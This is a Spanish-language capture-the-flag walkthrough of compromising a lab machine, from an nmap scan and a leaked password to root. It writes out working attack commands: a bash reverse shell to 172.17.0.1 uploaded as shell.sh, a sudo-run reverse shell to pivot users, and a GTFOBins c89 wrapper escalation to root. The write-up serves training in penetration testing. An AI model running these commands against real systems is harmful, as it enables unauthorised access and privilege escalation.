<img width="517" alt="image" src="https://github.com/user-attachments/assets/39a3ac77-50c3-41ca-b1f9-e7446b57c675" />



<img width="431" alt="image" src="https://github.com/user-attachments/assets/97436ac7-c029-4662-909b-42d837700f82" />


Empezamos con un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 172.17.0.2**


<img width="338" alt="image" src="https://github.com/user-attachments/assets/5b0d1913-78db-46c8-85f3-d275a8a1f612" />


Se verifica lo que vemos en una url por el puerto **80**


<img width="794" alt="image" src="https://github.com/user-attachments/assets/0a7e96f0-42ca-476a-aed8-601379ae6312" />


y verificamos lo que vemos por el puerto **7777**, vemos un directorio que pone **/secret** que aloja un **history.txt**


<img width="305" alt="image" src="https://github.com/user-attachments/assets/7ef9ffd2-75e6-42e8-8785-86f9938b07f1" />
<img width="251" alt="image" src="https://github.com/user-attachments/assets/481479ec-2c7f-4d55-bb35-2301e2fb2619" />


Donde encontramos una contraseña **super_secure_password**


<img width="959" alt="image" src="https://github.com/user-attachments/assets/643b6fd2-dc1d-4c56-a3de-a0270a1c4ca6" />


Esta contraseña la probaremos en la web alojada en el puerto **80**


<img width="396" alt="image" src="https://github.com/user-attachments/assets/44ead6cc-a6a4-4b49-913a-c3e18b7011a9" />


Nos redirige a otra página


<img width="451" alt="image" src="https://github.com/user-attachments/assets/e3a61cdf-2db7-453f-87b1-e052735b41ba" />


Realizo una prueba escribiendo cualquier cosa y dandole un nombre y le damos al botón que este incluye, observando que este archivo lo envia o lo crea en los archivos encontrados en el puerto **7777*



<img width="386" alt="image" src="https://github.com/user-attachments/assets/790a9fce-a9d6-41d8-9856-b8f7ddf46406" />
<img width="302" alt="image" src="https://github.com/user-attachments/assets/13621c60-419d-4844-9096-1ec7f6114ba1" />



Tras observar esto, probamos ejecutar un archivo **shell.sh** , que incluya el siguiente contenido **bash -i >& /dev/tcp/172.17.0.1/1234 0>&1**, pero antes pondré mi kali en escucha con **nc -lvnp 1234**


<img width="130" alt="image" src="https://github.com/user-attachments/assets/6137581a-3a73-4234-8849-641fe2ffb73e" />
<img width="581" alt="image" src="https://github.com/user-attachments/assets/ed480521-f1c9-4ae6-a43b-c88770196c3c" />


nos fijamos bien de que debemos de tener el nombre de **shell.sh** o el que queramos usar con extension **.sh**, en este campo sino no funcionará


<img width="457" alt="image" src="https://github.com/user-attachments/assets/df4801c6-be57-4a56-ac65-a1b560fa36c1" />


Le damos a **Fetch configuration** y ya tendremo acceso a la máquina.


<img width="455" alt="image" src="https://github.com/user-attachments/assets/555c712d-d02c-4b8e-8f0b-628986af3c86" />


Obtenemos prompt ejecutando **python3 -c 'import pty; pty.spawn("/bin/bash")'** y realizamos tratamiento de la **TTY** para poder ejecutar comandos como **sudo** y para que no se nos salga de la máquina victima


<img width="283" alt="image" src="https://github.com/user-attachments/assets/87e4adc9-4184-4bf1-9d97-f420b627b73c" />


Ahora vamos a **/home** y vemos los usuarios existentes


<img width="287" alt="image" src="https://github.com/user-attachments/assets/960d0dc9-41fb-4ccf-99cb-88a2e84afdec" />


al entrar en **codebad** encontramos dos archivos


<img width="195" alt="image" src="https://github.com/user-attachments/assets/58531f1c-9aa6-4255-ab58-709c8283a7d7" />


en el directorio **secret** encontramos un archivo que pone **adivina.txt** y encontramos la siguiente adivinanza


<img width="269" alt="image" src="https://github.com/user-attachments/assets/45334d60-93ad-4625-aa4a-7865929e7ca4" />



Por lo que leo la adivinanza entiendo que el comportamiemto al ser igual que un virus pero no lo es es un **malware** entiendo que eso es algo que oculta, asi que me lo tomo como una password, ahora toca probar con el usuario **codebad** verifico que existe este usuario con un **cat /etc/passwd**


<img width="315" alt="image" src="https://github.com/user-attachments/assets/a686ed1f-ee1c-46c9-9759-4f416aa32383" />


pruebo la contraseña **malware** y el usuario **codebad**


<img width="245" alt="image" src="https://github.com/user-attachments/assets/33047a77-5bad-4abd-adc3-8587c5bd4d21" />


tras logearme como **codebad**, hago un **sudo -l** y me indica como logearme como **metadata**, recordemos que este archivo **code** se encuentra en **/home**


<img width="413" alt="image" src="https://github.com/user-attachments/assets/f9e18dd2-ab8b-49b5-a433-316e446bddbb" />



Como en **GTFobins** no vemos el **SUDO** para explotar probaremos diferentes maneras, encontrando que la manera correcta es usandolo para ejecutar una reverse shell, así que lo usaremos de la siguiente manera, **sudo -u metadata /home/codebad/code "bash -c 'bash -i >& /dev/tcp/172.17.0.1/1122 0>&1'"**
pero primero ponemos nuestra máquina en escucha **nc -lvnp 1122**


<img width="473" alt="image" src="https://github.com/user-attachments/assets/b350e997-bda3-47aa-b8cc-f9b714925333" />



Ya somos el usuario **metadata**


<img width="304" alt="image" src="https://github.com/user-attachments/assets/34128b7f-e5c9-48d0-814e-6262e16ed582" />



Al acceder a **/home** vemos la flag **user.txt** y una **pass.txt**


<img width="287" alt="image" src="https://github.com/user-attachments/assets/1920d1bf-d08e-40b0-93d5-8eb1b5f063b4" />



No encontramos nada, ya que no tenemos la pass de metadata, pero si encontramos un archivo en **/usr/local/bin/** llamado **metadatosmalo**, que contiene lo siguiente


<img width="256" alt="image" src="https://github.com/user-attachments/assets/6c971972-15a3-4591-ba4a-0c52ecf17011" />
<img width="303" alt="image" src="https://github.com/user-attachments/assets/39663ae8-3565-42f9-a62a-6ecd7f61dcac" />


Tras dar algunas vueltas, he decidido probar **metadatosmalos** como contraseña de **metadata** y ha resultado, asi que he podido hacer un **sudo -l** y he visto que podemos escalar explotando el binario **C89**



<img width="395" alt="image" src="https://github.com/user-attachments/assets/7614ad20-30ab-4b99-8482-d15e7fb5e34b" />
<img width="817" alt="image" src="https://github.com/user-attachments/assets/939798ad-a641-4b48-a991-3218868479f0" />


Ejecutaremos el siguiente comando **sudo /usr/bin/c89 -wrapper /bin/sh,-s .** como indica la web de **GTFOBINS** para escalar privilegios 


<img width="388" alt="image" src="https://github.com/user-attachments/assets/49317d52-f5d4-4dd6-adc4-35f27c097332" />


Ya somos **root**


<img width="399" alt="image" src="https://github.com/user-attachments/assets/0f41e057-7d66-4eab-8c7e-de87f98e7142" />



























